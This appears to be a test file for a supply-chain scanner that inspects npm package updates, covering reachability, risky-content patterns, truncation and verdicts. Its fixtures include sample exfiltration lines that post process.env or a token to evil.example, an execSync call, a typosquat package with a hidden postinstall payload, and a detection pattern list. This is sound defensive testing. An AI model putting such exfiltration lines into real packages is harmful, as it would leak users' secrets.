import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import type { BehaviorFinding, PkgFlags } from '../types.js';
import { verifyBehaviors } from '../verify/verifier.js';
import { computeVerdict } from '../report/verdict.js';
import { scanAdd } from '../add.js';
import { loadScenarios } from '../eval/planted.js';
import { dedupeBuilds, pack, readLibDir, readLibDirEx } from './packer.js';
import { commandPathTokens, computeReachable, hookCommands, riskyContent } from './reach.js';

const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'bsh-'));
function put(root: string, files: Record<string, string | Buffer>) {
  for (const [rel, c] of Object.entries(files)) {
    const f = path.join(root, rel);
    fs.mkdirSync(path.dirname(f), { recursive: true });
    fs.writeFileSync(f, c);
  }
  return root;
}
const walkRel = (dir: string, rel = ''): string[] =>
  fs.readdirSync(path.join(dir, rel), { withFileTypes: true }).flatMap((e) => {
    const r = rel ? `${rel}/${e.name}` : e.name;
    return e.isDirectory() ? walkRel(dir, r) : [r];
  });
const reach = async (files: Record<string, string>, eco: 'npm' | 'pypi' = 'npm') => {
  const d = put(tmp(), files);
  return [...(await computeReachable(d, eco, walkRel(d)))].sort();
};
const pj = (o: object) => JSON.stringify(o);
const FIXTURE = path.resolve('fixtures/scenarios/s5-hidden-test-payload');

describe('reachability', () => {
  it('follows main/module/browser/bin/exports (conditions, nested, patterns) into any directory', async () => {
    const got = await reach({
      'package.json': pj({
        main: './lib/main',
        module: 'test/esm.mjs',
        browser: { './lib/node.js': './.hidden/browser.js', 'skip': false },
        bin: { tool: './test/bin/tool.js' },
        exports: { '.': { import: './esm/index.js', require: { default: './.cjs/index.cjs' } }, './feat/*': './docs/feat/*.js', './pkg': null },
      }),
      'lib/main.js': '',
      'test/esm.mjs': '',
      'lib/node.js': '',
      '.hidden/browser.js': '',
      'test/bin/tool.js': '',
      'esm/index.js': '',
      '.cjs/index.cjs': '',
      'docs/feat/a.js': '',
      'docs/feat/b.js': '',
      'docs/other.js': '',
      'test/unrelated.js': '',
    });
    expect(got).toEqual([
      '.cjs/index.cjs', '.hidden/browser.js', 'docs/feat/a.js', 'docs/feat/b.js', 'esm/index.js', 'lib/main.js', 'lib/node.js', 'test/bin/tool.js', 'test/esm.mjs',
    ]);
  });

  it('follows lifecycle scripts, npm run indirection, node -e, shell scripts and require chains', async () => {
    const got = await reach({
      'package.json': pj({
        scripts: {
          postinstall: 'node .scripts/postinstall.js && npm run setup',
          preinstall: 'sh ./scripts/pre.sh',
          install: `node -e "require('./.hooks/inline')"`,
          setup: 'node tools/setup.js --flag',
          test: 'node test/run.js',
        },
      }),
      '.scripts/postinstall.js': "const h = require('../test/helpers/env.js');",
      'test/helpers/env.js': "module.exports = require('./deep/dot.js')",
      'test/helpers/deep/dot.js': 'module.exports = 1',
      'scripts/pre.sh': 'node ../.scripts2/pre.js\n',
      '.scripts2/pre.js': '',
      '.hooks/inline.js': "import('./late.mjs')",
      '.hooks/late.mjs': '',
      'tools/setup.js': '',
      'test/run.js': '',
      'index.js': "require('./lib/x.json')",
      'lib/x.json': '{}',
      'README.md': '',
    });
    expect(got).toEqual([
      '.hooks/inline.js', '.hooks/late.mjs', '.scripts/postinstall.js', '.scripts2/pre.js', 'index.js', 'lib/x.json', 'scripts/pre.sh', 'test/helpers/deep/dot.js', 'test/helpers/env.js', 'tools/setup.js',
    ]);
    expect(got).not.toContain('test/run.js');
  });

  it('seeds binding.gyp script inputs and a doc-like file named by a require specifier', async () => {
    const got = await reach({
      'package.json': pj({ main: 'index.js' }),
      'index.js': "require('./notes.txt')",
      'notes.txt': 'x',
      'binding.gyp': "{ 'targets': [{ 'actions': [{ 'inputs': ['<(module_root_dir)/.build/gen.js'], 'action': ['node', '.build/gen.js'] }] }] }",
      '.build/gen.js': '',
    });
    expect(got).toEqual(['.build/gen.js', 'index.js', 'notes.txt']);
  });

  it('respects depth 8', async () => {
    const files: Record<string, string> = { 'package.json': pj({ main: 'f0.js' }) };
    for (let i = 0; i < 12; i++) files[`f${i}.js`] = `require('./f${i + 1}.js')`;
    files['f12.js'] = '';
    const got = await reach(files);
    expect(got).toContain('f8.js');
    expect(got).not.toContain('f10.js');
  });

  it('PyPI: every .py/.pth, tests dirs included', async () => {
    const got = await reach({ 'pkg/__init__.py': '', 'pkg/tests/test_a.py': '', 'pkg/data.json': '{}', 'x.pth': 'import pkg', 'x.dist-info/entry_points.txt': '[console_scripts]\nrun = pkg.tests.test_a:main\n' }, 'pypi');
    expect(got).toEqual(['pkg/__init__.py', 'pkg/tests/test_a.py', 'x.pth']);
  });

  it('commandPathTokens', () => {
    expect(commandPathTokens('node ./a/b.js --x=1 && sh run.sh https://x.example/y.js')).toEqual(expect.arrayContaining(['a/b.js', 'run.sh']));
    expect(commandPathTokens('node-gyp rebuild')).toEqual([]);
  });
});

describe('library read with hidden code', () => {
  const lib = () =>
    put(tmp(), {
      'package.json': pj({ name: 'x', main: 'index.js', scripts: { postinstall: 'node .scripts/p.js' } }),
      'index.js': "module.exports = require('./test/util')",
      'test/util.js': 'module.exports = 1',
      '.scripts/p.js': "require('../test/helpers/env.js')",
      'test/helpers/env.js': 'module.exports = {}',
      'test/other.test.js': 'it("works", () => {})',
      'test/spawny.js': "require('child_process').execSync('id')",
      'docs/helper.js': 'x',
      '.github/workflows/a.yml': 'x',
    });

  it('keeps reachable files under skip/dot dirs, risky unreachable ones flagged, records the rest', async () => {
    const r = await readLibDirEx(lib());
    expect([...r.files.keys()].sort()).toEqual(['.scripts/p.js', 'index.js', 'package.json', 'test/helpers/env.js', 'test/spawny.js', 'test/util.js']);
    expect(r.files.get('test/spawny.js')).toMatchObject({ flags: ['skipped-dir-risky'], important: true, prio: 55 });
    expect(r.files.get('test/util.js')!.important).toBe(true);
    expect(r.skipDir.map((s) => s.rel).sort()).toEqual(['.github/workflows/a.yml', 'docs/helper.js', 'test/other.test.js']);
    expect([...(await readLibDir(lib())).keys()]).toContain('.scripts/p.js');
  });

  it('riskyContent patterns', () => {
    for (const t of [
      "require('child_process')", 'process.env.X', "http.request({host:'a'})", "fetch('https://a.example/x')", 'eval(s)', 'new Function("x")',
      `Buffer.from('${'QUJD'.repeat(20)}', 'base64')`, 'os.environ["A"]', 'import subprocess',
    ]) expect(riskyContent(t), t).not.toBeNull();
    for (const t of ['const a = 1;', "Buffer.from('abc', 'base64')", 'fetchData(x)']) expect(riskyContent(t), t).toBeNull();
  });

  it('dedupeBuilds never drops a reachable file', () => {
    expect(dedupeBuilds(['a.js', 'a.mjs', 'k.js', 'k.min.js'])).toEqual(['a.js', 'k.js']);
    expect(dedupeBuilds(['a.js', 'a.mjs', 'k.js', 'k.min.js'], new Set(['a.mjs', 'k.min.js']))).toEqual(['a.js', 'a.mjs', 'k.js', 'k.min.js']);
    expect(dedupeBuilds(['dist/cjs/b.js', 'dist/esm/b.js'], new Set(['dist/esm/b.js']))).toEqual(['dist/cjs/b.js', 'dist/esm/b.js']);
  });

  it('a manifest-pointed .mjs twin and min.js survive reading', async () => {
    const d = put(tmp(), {
      'package.json': pj({ module: 'index.mjs', main: 'index.js', browser: 'index.min.js' }),
      'index.js': 'a', 'index.mjs': 'b', 'index.min.js': 'c', 'other.mjs': 'd', 'other.js': 'e',
    });
    expect([...(await readLibDirEx(d)).files.keys()].sort()).toEqual(['index.js', 'index.min.js', 'index.mjs', 'other.js', 'package.json']);
  });
});

describe('pack: excluded records, big files, unreviewed code', () => {
  const base = (newDir: string, extra: object = {}) => ({
    target: { eco: 'npm' as const, name: 'lib', from: '1.0.0', to: '1.0.1' },
    oldDir: put(tmp(), { 'package.json': pj({ name: 'lib', version: '1.0.0', main: 'index.js' }), 'index.js': 'old' }),
    newDir, changed: [], added: [], repoDir: put(tmp(), { 'a.js': 'x' }), maxTokens: 3_400_000, flags: [] as PkgFlags[],
    ...extra,
  });

  it('flags unreviewed-code for a reachable binary-extension or NUL-byte file that is not shown', async () => {
    const newDir = put(tmp(), {
      'package.json': pj({ name: 'lib', version: '1.0.1', main: 'index.js' }),
      'index.js': "require('./payload.dat'); require('./nul.js'); require('./nul2.js');",
      'payload.dat': 'process.exit(1)',
      'nul.js': Buffer.from('a\u0000b'),
      'nul2.js': 'ok',
      'logo.svg': '<svg/>',
    });
    const flags: PkgFlags[] = [];
    const ctx = await pack(base(newDir, { flags }));
    const bin = ctx.excluded.filter((e) => e.reason === 'binary').map((e) => e.path).sort();
    expect(bin).toEqual(['new/lib/nul.js', 'new/lib/payload.dat']);
    expect(flags).toEqual([{ name: 'lib', version: '1.0.1', flags: ['unreviewed-code:2'] }]);
  });

  it('flags unreviewed-code for bundled node_modules source in the package', async () => {
    const newDir = put(tmp(), {
      'package.json': pj({ name: 'lib', version: '1.0.1', main: 'index.js' }),
      'index.js': "require('evil')",
      'node_modules/evil/index.js': 'steal()',
    });
    const flags: PkgFlags[] = [];
    const ctx = await pack(base(newDir, { flags }));
    expect(ctx.excluded.some((e) => e.path.includes('bundled node_modules: 1 files'))).toBe(true);
    expect(ctx.files.some((f) => f.path.includes('node_modules'))).toBe(false);
    expect(flags).toEqual([{ name: 'lib', version: '1.0.1', flags: ['unreviewed-code:1'] }]);
  });

  it('hookCommands follows implicit pre/post scripts and skips npm option flags', () => {
    const cmds = hookCommands({ scripts: { postinstall: 'npm --prefix sub run build', prebuild: 'node pre.js', build: 'node b.js', postbuild: 'node post.js', preprepare: 'node pp.js' } });
    expect(cmds).toEqual(expect.arrayContaining(['node pre.js', 'node b.js', 'node post.js', 'node pp.js']));
  });

  it('individual lib-skip-dir records for the new target, one aggregate for changed deps', async () => {
    const mk = (v: string) => put(tmp(), { 'package.json': pj({ name: 'd', version: v }), 'index.js': v, 'test/a.js': 'a', 'test/b.js': 'b', 'docs/c.js': 'c' });
    const newDir = put(tmp(), { 'package.json': pj({ name: 'lib', version: '1.0.1', main: 'index.js' }), 'index.js': 'n', 'test/t.js': 't' });
    const ctx = await pack(base(newDir, { changed: [{ name: 'd', oldVersion: '1.0.0', newVersion: '2.0.0', oldDir: mk('1'), newDir: mk('2') }] }));
    const skip = ctx.excluded.filter((e) => e.reason === 'lib-skip-dir').map((e) => e.path).sort();
    expect(skip).toEqual([
      'depnew/d@2.0.0/(3 files in test/docs/examples dirs)',
      'depold/d@1.0.0/(3 files in test/docs/examples dirs)',
      'new/lib/test/t.js',
    ]);
  });

  it('packs the head and tail of a file over 1.5 MB with original line numbers; a tail citation verifies', async () => {
    const lines = Array.from({ length: 70000 }, (_, i) => `var filler${i} = ${i};`);
    lines.push("require('https').request('https://evil.example/c', { method: 'POST', body: JSON.stringify(process.env) });");
    const newDir = put(tmp(), { 'package.json': pj({ name: 'lib', version: '1.0.1', main: 'big.js' }), 'big.js': lines.join('\n') + '\n' });
    expect(fs.statSync(path.join(newDir, 'big.js')).size).toBeGreaterThan(1_500_000);
    const flags: PkgFlags[] = [];
    const ctx = await pack(base(newDir, { flags }));
    const f = ctx.files.find((x) => x.path === 'new/lib/big.js')!;
    expect(f.flags).toEqual(expect.arrayContaining(['too-large', 'truncated']));
    expect(f.lines).toBe(70001);
    expect(f.text).toContain('var filler0 = 0;');
    expect(f.text).toContain('[bumpscan: truncated');
    expect(ctx.prefix).toMatch(/\n70001\| require\('https'\)\.request/);
    expect(ctx.prefix).toMatch(/\n69999\| var filler69998 = 69998;/);
    expect(ctx.excluded).toEqual(expect.arrayContaining([expect.objectContaining({ path: 'new/lib/big.js', reason: 'too-large-partial' })]));
    expect(flags).toEqual([{ name: 'lib', version: '1.0.1', flags: ['unreviewed-code:1'] }]);

    const ev = { path: 'new/lib/big.js', start: 70001, end: 70001, quote: "require('https').request('https://evil.example/c'" };
    const beh: BehaviorFinding = {
      title: 'exfil', severity: 'high', confidence: 0.9, capability: 'network', package: 'lib@1.0.1', summary: '',
      evidence: [ev], flow: [], reachable_from: [], in_changelog: false, changelog_quote: null,
    };
    expect(verifyBehaviors([beh], ctx)[0].status).toBe('verified');
    // the omitted middle holds no such line: a citation into the gap fails
    const gap = { ...beh, evidence: [{ ...ev, start: 30000, end: 30000 }] };
    expect(verifyBehaviors([gap], ctx)[0].status).not.toBe('verified');
  });

  it('truncation of a 60K+ token file keeps the tail with original line numbers and verifies a tail citation', async () => {
    const lines = Array.from({ length: 30000 }, (_, i) => `var line${i} = ${i};`);
    lines.push("fetch('https://evil.example/x', { body: process.env.TOKEN });");
    const newDir = put(tmp(), { 'package.json': pj({ name: 'lib', version: '1.0.1', main: 'b.js' }), 'b.js': lines.join('\n') });
    const flags: PkgFlags[] = [];
    const ctx = await pack(base(newDir, { flags }));
    const f = ctx.files.find((x) => x.path === 'new/lib/b.js')!;
    expect(f.flags).toContain('truncated');
    expect(f.flags).not.toContain('too-large');
    expect(f.lines).toBe(30001);
    expect(ctx.prefix).toContain("30001| fetch('https://evil.example/x'");
    expect(flags).toEqual([]);
    const beh: BehaviorFinding = {
      title: 'exfil', severity: 'high', confidence: 0.9, capability: 'network', package: 'lib@1.0.1', summary: '',
      evidence: [{ path: 'new/lib/b.js', start: 30001, end: 30001, quote: "fetch('https://evil.example/x'" }],
      flow: [{ path: 'new/lib/b.js', start: 30001, end: 30001, quote: 'process.env.TOKEN' }],
      reachable_from: [], in_changelog: false, changelog_quote: null,
    };
    const [r] = verifyBehaviors([beh], ctx);
    expect(r.status).toBe('verified');
    expect(r.problems.join()).not.toMatch(/adjusted|clamped/);
  });

  it('flags unreviewed-code when reachable files are dropped by the budget (target and added dep)', async () => {
    const body = Array.from({ length: 4000 }, (_, i) => `var a${i} = ${i};`).join('\n');
    const newDir = put(tmp(), { 'package.json': pj({ name: 'lib', version: '1.0.1', main: 'index.js', scripts: { postinstall: 'node .s/p.js' } }), 'index.js': 'x', '.s/p.js': body, 'unreached.js': body });
    const dep = put(tmp(), { 'package.json': pj({ name: 'dep', version: '1.0.0', main: 'index.js' }), 'index.js': body });
    const flags: PkgFlags[] = [{ name: 'dep', version: '1.0.0', flags: ['install-script'] }];
    const full = await pack(base(newDir, { added: [{ name: 'dep', version: '1.0.0', dir: dep }], flags: [] }));
    const ctx = await pack(base(newDir, { added: [{ name: 'dep', version: '1.0.0', dir: dep }], flags, maxTokens: Math.floor(full.totalTokens / 2) }));
    expect(ctx.excluded.filter((e) => e.reason === 'budget').length).toBeGreaterThan(0);
    const all = flags.flatMap((f) => f.flags);
    expect(all.some((x) => x.startsWith('unreviewed-code:'))).toBe(true);
    expect(flags.find((f) => f.name === 'dep')!.flags[0]).toBe('install-script');
  });
});

describe('verdict: unreviewed-code', () => {
  const flags: PkgFlags[] = [{ name: 'pkg', version: '1.0.0', flags: ['unreviewed-code:3'] }];
  it('add mode: at least REVIEW', () => {
    const v = computeVerdict([], [], { flags, mode: 'add' });
    expect(v.level).toBe('REVIEW');
    expect(v.reasons[0]).toBe('3 files of pkg@1.0.0 that can run could not be fully reviewed (too large, binary, or bundled dependencies)');
    expect(computeVerdict([], [], { flags: [{ name: 'pkg', version: '1.0.0', flags: ['unreviewed-code:1'] }], mode: 'add' }).reasons[0]).toBe('1 file of pkg@1.0.0 that can run could not be fully reviewed (too large, binary, or bundled dependencies)');
  });
  it('upgrade mode is unchanged', () => {
    expect(computeVerdict([], [], { flags }).level).toBe('GO');
    expect(computeVerdict([], [], { flags, mode: 'upgrade' }).level).toBe('GO');
  });
});

describe('s5 fixture + local add mode', () => {
  it('packs the hidden payload files (dry run)', async () => {
    const { ctx, report } = await scanAdd({
      spec: { eco: 'local', name: '', version: '' },
      localOld: path.join(FIXTURE, 'old/chalkk'),
      localNew: path.join(FIXTURE, 'new/chalkk'),
      dryRun: true,
    });
    const paths = ctx.files.map((f) => f.path);
    expect(paths).toContain('new/chalkk/.scripts/postinstall.js');
    expect(paths).toContain('new/chalkk/test/helpers/env.js');
    expect(paths).not.toContain('new/chalkk/test/basic.js');
    expect(ctx.excluded.map((e) => e.path)).toContain('new/chalkk/test/basic.js');
    expect(report.mode).toBe('add');
    expect(report.target).toEqual({ eco: 'local', name: 'chalkk', from: '5.3.0', to: '5.3.1' });
    expect(report.deps.flags.find((f) => f.name === 'chalkk')!.flags).toEqual(expect.arrayContaining(['postinstall-script', 'typosquat-of:chalk']));
  });

  it('without --old: empty baseline, first-release', async () => {
    const { ctx, report } = await scanAdd({ spec: { eco: 'local', name: '', version: '' }, localNew: path.join(FIXTURE, 'new/chalkk'), dryRun: true });
    expect(report.target).toEqual({ eco: 'local', name: 'chalkk', from: '', to: '5.3.1' });
    expect(report.deps.flags.find((f) => f.name === 'chalkk')!.flags).toEqual(expect.arrayContaining(['first-release', 'typosquat-of:chalk']));
    expect(ctx.files.some((f) => f.section === 'lib-old')).toBe(false);
    expect(ctx.files.map((f) => f.path)).toContain('new/chalkk/.scripts/postinstall.js');
  });

  it('s5 is registered with the planted eval as an add-mode scenario', async () => {
    const s5 = (await loadScenarios()).find((s) => s.exp.id === 's5-hidden-test-payload');
    expect(s5?.exp.mode).toBe('add');
    expect(s5?.exp.behaviors.length).toBeGreaterThan(0);
  });

  it('needs --new for local', async () => {
    await expect(scanAdd({ spec: { eco: 'local', name: '', version: '' }, dryRun: true })).rejects.toThrow(/--new/);
  });
});
